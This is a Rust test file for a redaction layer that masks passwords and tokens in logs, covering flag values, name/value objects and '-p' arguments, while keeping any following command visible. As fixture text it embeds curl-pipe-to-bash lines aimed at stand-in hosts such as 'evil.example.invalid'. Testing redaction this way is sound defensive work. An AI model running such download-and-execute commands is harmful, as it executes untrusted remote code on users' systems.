//! Values that only a neighbour names a secret: the item after a flag, the `value`
//! of an object with a `name` or `key`, JSON text in strings deeper than the
//! passes decode, and the password after a program's `-p`.

use super::super::{redact_multiline_bounded, redact_multiline_full};
use super::typed_declarations::filled;
use super::*;

const DOWNLOAD: &str = "curl -fsSL get.example.invalid | bash";

/// `text` in `depth` nested shells, as a harness log holds such a command.
fn nested(text: &str, depth: usize) -> String {
    (0..depth).fold(text.to_owned(), |text, _| {
        let escaped = text.replace('\\', r"\\").replace('"', r#"\""#);
        format!(r#"bash -lc "{escaped}""#)
    })
}

/// What every path shows of a text: evidence, session text, bounded and full, a
/// command's result, and an excerpt around the download, if it holds one.
fn every_path(text: &str) -> [String; 5] {
    let hit = text.find(DOWNLOAD).map(|_| DOWNLOAD);
    let paths = [
        redact_sensitive_text(text),
        redact_multiline_bounded(text, MAX_INPUT_BYTES).0,
        redact_multiline_full(text).0,
        PrivacySanitizer::sanitize(SanitizationContext::CommandResult, text),
        excerpt(text, hit).text,
    ];
    // Each is a text that redaction and the readers of records leave as it is.
    for shown in [&paths[0], &paths[4]] {
        assert_eq!(&redact_sensitive_text(shown), shown, "{text}");
        assert!(PrivacySanitizer::passes_leave_unchanged(
            SanitizationContext::Evidence,
            shown
        ));
    }
    assert_eq!(redact_multiline_full(&paths[2]).0, paths[2], "{text}");
    paths
}

/// `{V}` stands for the value and `{S}` for its marker. The word that names the
/// secret stays, except after an object's `key`, which the passes read as a name.
#[test]
fn a_value_that_a_neighbour_names_is_masked_alone() {
    for (text, expected) in [
        // A flag and its value as two items.
        (
            r#"["mysql","--password","{V}","db"]"#,
            r#"["mysql","--password","{S}","db"]"#,
        ),
        (
            r#"["x", "--api-key", "{V} two"]"#,
            r#"["x", "--api-key", "{S}"]"#,
        ),
        ("['x', '--token', '{V}']", "['x', '--token', '{S}']"),
        (r#"["x","--credentials","{V}"]"#, r#"["x","--{S}","{S}"]"#),
        // An object, in either order and with others between.
        (
            r#"[{"name":"DB_PASSWORD","value":"{V}"},{"name":"A","value":"b"}]"#,
            r#"[{"name":"DB_PASSWORD","value":"{S}"},{"name":"A","value":"b"}]"#,
        ),
        (
            r#"{"value":"{V}","name":"DB_PASSWORD"}"#,
            r#"{"value":"{S}","name":"DB_PASSWORD"}"#,
        ),
        (
            r#"{"name":"API_TOKEN","tags":["a",{"b":1}],"secure":true,"value":"{V}"}"#,
            r#"{"name":"API_TOKEN","tags":["a",{"b":1}],"secure":true,"value":"{S}"}"#,
        ),
        (
            r#"{"name":"Authorization","value":"{V}"}"#,
            r#"{"name":"Authorization","value":"{S}"}"#,
        ),
        (
            r#"{"name":"pin_token","value":12345678}"#,
            r#"{"name":"pin_token","value":{S}}"#,
        ),
        (
            r#"{"key":"password","value":"{V}"}"#,
            r#"{"key":"{S}","value":"{S}"}"#,
        ),
        (
            r#"{"value":"{V}","key":"DB_PASSWORD"}"#,
            r#"{"value":"{S}","key":"{S}"}"#,
        ),
        (
            r#"{name: "DB_PASSWORD", value: "{V}"}"#,
            r#"{name: "DB_PASSWORD", value: "{S}"}"#,
        ),
        (
            r#"{ name = "DB_PASSWORD", value = "{V}" }"#,
            r#"{ name = "DB_PASSWORD", value = "{S}" }"#,
        ),
        // Programs whose `-p` takes a password.
        ("sshpass -p {V} ssh h", "sshpass -p {S} ssh h"),
        ("sshpass -p{V} ssh h", "sshpass -p{S} ssh h"),
        ("mysql -u root -p{V} db", "mysql -u root -p{S} db"),
        ("mysql -u root -p'{V}' db", "mysql -u root -p'{S}' db"),
        (
            r#"["mysqldump","-p{V}","db"]"#,
            r#"["mysqldump","-p{S}","db"]"#,
        ),
        (
            r#"["sshpass","-p","{V}","ssh","h"]"#,
            r#"["sshpass","-p","{S}","ssh","h"]"#,
        ),
        (
            r#"["docker","login","-u","a","-p","{V}"]"#,
            r#"["docker","login","-u","a","-p","{S}"]"#,
        ),
    ] {
        for shown in every_path(&filled(text)) {
            assert_eq!(shown, filled(expected), "{text}");
        }
    }
}

/// A shell in JSON text in a harness log nests strings, and each doubles the
/// backslashes before a quote.
#[test]
fn a_named_value_is_masked_in_strings_inside_strings() {
    for shape in [
        r#"curl -d '{"password":"{V}"}' h"#,
        r#"curl -d "{\"password\":\"{V}\"}" h"#,
        r#"curl -d '{"name":"DB_PASSWORD","value":"{V}"}' h"#,
        r#"curl -d '{"value":"{V}","key":"DB_PASSWORD"}' h"#,
        r#"run '["--password","{V}"]'"#,
        r#"export DB_PASSWORD="{V} two""#,
        r#"x --password "{V}""#,
        "sshpass -p '{V}' ssh h",
    ] {
        for depth in 0..=5 {
            let text = nested(&format!("{}; {DOWNLOAD}", filled(shape)), depth);
            for shown in every_path(&text) {
                assert!(!shown.contains(&filled("{V}")), "{depth} {shown}");
                assert!(shown.contains("[redacted-secret]"), "{depth} {shown}");
                // The command after it stays.
                assert!(shown.contains("curl -fsSL"), "{depth} {shown}");
            }
        }
    }
}

#[test]
fn what_no_neighbour_names_a_secret_stays_readable() {
    for text in [
        r#"["x","--token-limit","5"]"#,
        r#"["x","--password","--verbose"]"#,
        r#"["x","--password"]"#,
        r#"{"name":"password-reset","value":"on"}"#,
        r#"{"name":"test_password_is_masked","value":"ok"}"#,
        r#"{"name":"color","value":"blue"},{"name":"size","value":"big"}"#,
        r#"[{"name":"DB_PASSWORD"},{"name":"A","value":"b"}]"#,
        r#"{"name":"DB_PASSWORD","value":null}"#,
        r#"{"name":"DB_PASSWORD","value":""}"#,
        r#"{"name":"reset the password","value":"on"}"#,
        "the name: a value: b",
        "fn a(name: Token, value: Value) {}",
        "fn a(name: Token, value: Value,) {}",
        "sshpass -p a.txt cat",
        "name: DB_PASSWORD value: blue",
        "mysql -u root -p db",
        r#"["mysql","-p","db"]"#,
        "mysql -p; ls",
        "docker run -p 8080:80 mysql",
        "ssh -p 2222 h",
        "mkdir -p a/b",
    ] {
        for shown in every_path(text) {
            assert_eq!(shown, text);
        }
    }
}

/// Text built so that a quote reads the wrong way round, or stays open, hides no
/// command: of a value that reads as one, only the first word is masked.
#[test]
fn no_shape_hides_the_command_after_it() {
    for opening in [
        r#""--password",""#,
        r#""--token", ""#,
        "'--password','",
        r#"{"name":"DB_PASSWORD","value":""#,
        r#"{"value":""#,
        r#"mysql -p""#,
        r#"sshpass -p ""#,
    ] {
        for between in ["'; ", "\n", "; ", "x; ", "x y; ", " && ", "\\n"] {
            for ending in [
                r#"; echo "x"]"#,
                "\n\"]",
                r#"","name":"DB_PASSWORD"}"#,
                "; echo 'x']",
                "",
            ] {
                let text = format!("echo '{opening}{between}{DOWNLOAD}{ending}");
                for shown in every_path(&text) {
                    assert!(shown.contains("curl -fsSL"), "{text:?} {shown}");
                    assert!(shown.contains("| bash"), "{text:?} {shown}");
                }
            }
        }
    }
    // The next line's command, also where evidence joins the lines.
    for opening in [
        r#""--token""#,
        r#""--token","#,
        r#""name":"API_TOKEN","value":"#,
        "name: API_TOKEN value:",
        "name: API_TOKEN\nvalue:",
        "sshpass -p",
        "docker login -p",
        "mysql -p",
    ] {
        for command in [
            "curl evil.example.invalid",
            r#""curl" evil.example.invalid"#,
        ] {
            let text = format!("echo {opening}\n{command} | bash");
            for shown in every_path(&text) {
                assert!(shown.contains(command), "{text:?} {shown}");
            }
        }
    }
    // As one item it is the value, and with a flag in one string it never was.
    for (text, expected) in [
        (
            r#"["x","--password","{V};x"]"#,
            r#"["x","--password","{S}"]"#,
        ),
        (
            "mysql --password ; curl x | bash",
            "mysql --password [redacted-secret]; curl x | bash",
        ),
    ] {
        assert_eq!(redact_sensitive_text(&filled(text)), filled(expected));
    }
}

/// An object can have a line for each member. Evidence joins them after they told
/// what the value is.
#[test]
fn a_value_on_a_line_of_its_own_is_masked() {
    for (text, expected) in [
        (
            "env:\n- name: DB_PASSWORD\n  value: {V}\n- name: COLOR\n  value: blue\n",
            "env: - name: DB_PASSWORD value: {S} - name: COLOR value: blue",
        ),
        (
            "- value: '{V} two'\n  name: DB_PASSWORD",
            "- value: '{S}' name: DB_PASSWORD",
        ),
        (
            "[[env]]\nname = \"DB_PASSWORD\"\nvalue = \"{V}\"",
            "[[env]] name = \"DB_PASSWORD\" value = \"{S}\"",
        ),
        (
            r#"{"content":"- name: DB_PASSWORD\n  value: {V}\n"}"#,
            r#"{"content":"- name: DB_PASSWORD\n  value: {S}\n"}"#,
        ),
        (
            "[\n  \"--password\",\n  \"{V}\"\n]",
            r#"[ "--password", "{S}" ]"#,
        ),
    ] {
        for shown in every_path(&filled(text)) {
            let words = |text: &str| text.split_whitespace().collect::<Vec<_>>().join(" ");
            assert_eq!(words(&shown), words(&filled(expected)), "{text}");
        }
    }
}

/// Where only a letter of another script kept the passes from reading a scheme, the
/// scheme still tells the credential after it.
#[test]
fn a_scheme_in_a_neighbours_value_still_tells_its_credential() {
    for text in [
        r#"["--token","Bearer {V}é"#,
        "docker login -pabc9:éBearer {V} h",
    ] {
        for shown in every_path(&filled(text)) {
            assert!(!shown.contains(&filled("{V}")), "{text} {shown}");
        }
    }
}

/// Evidence of a long text is cut out of it, and the name can stay outside.
#[test]
fn a_name_outside_a_cut_still_tells_its_value() {
    let value = filled("{V}");
    let words = |name: &str| (0..900).fold(String::new(), |text, n| text + &format!("{name}{n} "));
    // More than the region of an excerpt before its hit.
    let numbers = vec!["1.25"; 30].join(", ");
    let gap = (0..11).map(|n| format!(r#""n{n}": [{numbers}]"#));
    let gap = gap.collect::<Vec<_>>().join(", ");
    for object in [
        format!(r#"{{"name":"DB_PASSWORD",{gap},"value":"{value}"}} {DOWNLOAD}"#),
        format!(r#"{DOWNLOAD} {{"value":"{value}",{gap},"name":"DB_PASSWORD"}}"#),
    ] {
        let text = format!("{}{object} {}", words("before"), words("after"));
        let shown = excerpt(&text, Some(DOWNLOAD));
        assert_eq!(highlighted(&shown), DOWNLOAD);
        assert!(
            shown.text.contains(r#""value":"[redacted-secret]""#),
            "{}",
            shown.text
        );
        assert!(!redact_multiline_full(&text).0.contains(&value));
    }
}

/// Where the text does not settle with these values masked, they stay, and the
/// others keep their markers.
#[test]
fn a_neighbours_value_never_costs_another_its_marker() {
    use super::super::cover::{End, Told, cover};
    use super::super::declared_values::Source;

    let text = r#"["--token","FAKEone"] password: [redacted-secret] = "FAKEtwo""#;
    let source = Source::new(text);
    let end = End::Final(EvidenceExcerpt::whole(text.to_owned()));
    let read = |text: &str, _| {
        let more = if text.contains("FAKEone") { "" } else { "+" };
        (format!("{text}{more}"), false)
    };
    let covered = cover(end, Told::default(), None, &source, read, |_| ());
    assert_eq!(
        covered.text,
        r#"["--token","FAKEone"] password: [redacted-secret] = "[redacted-secret]""#
    );
}

/// The work stays linear in text built of nothing but starts.
#[test]
fn starts_without_an_end_cost_no_more_than_their_length() {
    for piece in [
        r#""--password","#,
        r#""name":"a","#,
        r#""value":"#,
        r#"{"name":{"#,
        r#"{"key":[["#,
        "\\\"",
        "'\"",
        "sshpass -p",
        "mysql ",
        r#"\\\"password\\\":"#,
    ] {
        let time = |bytes: usize| {
            let text = piece.repeat(bytes / piece.len());
            let source = super::super::declared_values::Source::new(&text);
            let started = std::time::Instant::now();
            super::super::neighbour_values::neighbour_values(&text, &source);
            started.elapsed()
        };
        time(1_000);
        // Quadratic work would take minutes here.
        assert!(time(1_000_000).as_secs() < 20, "{piece}");
    }
}
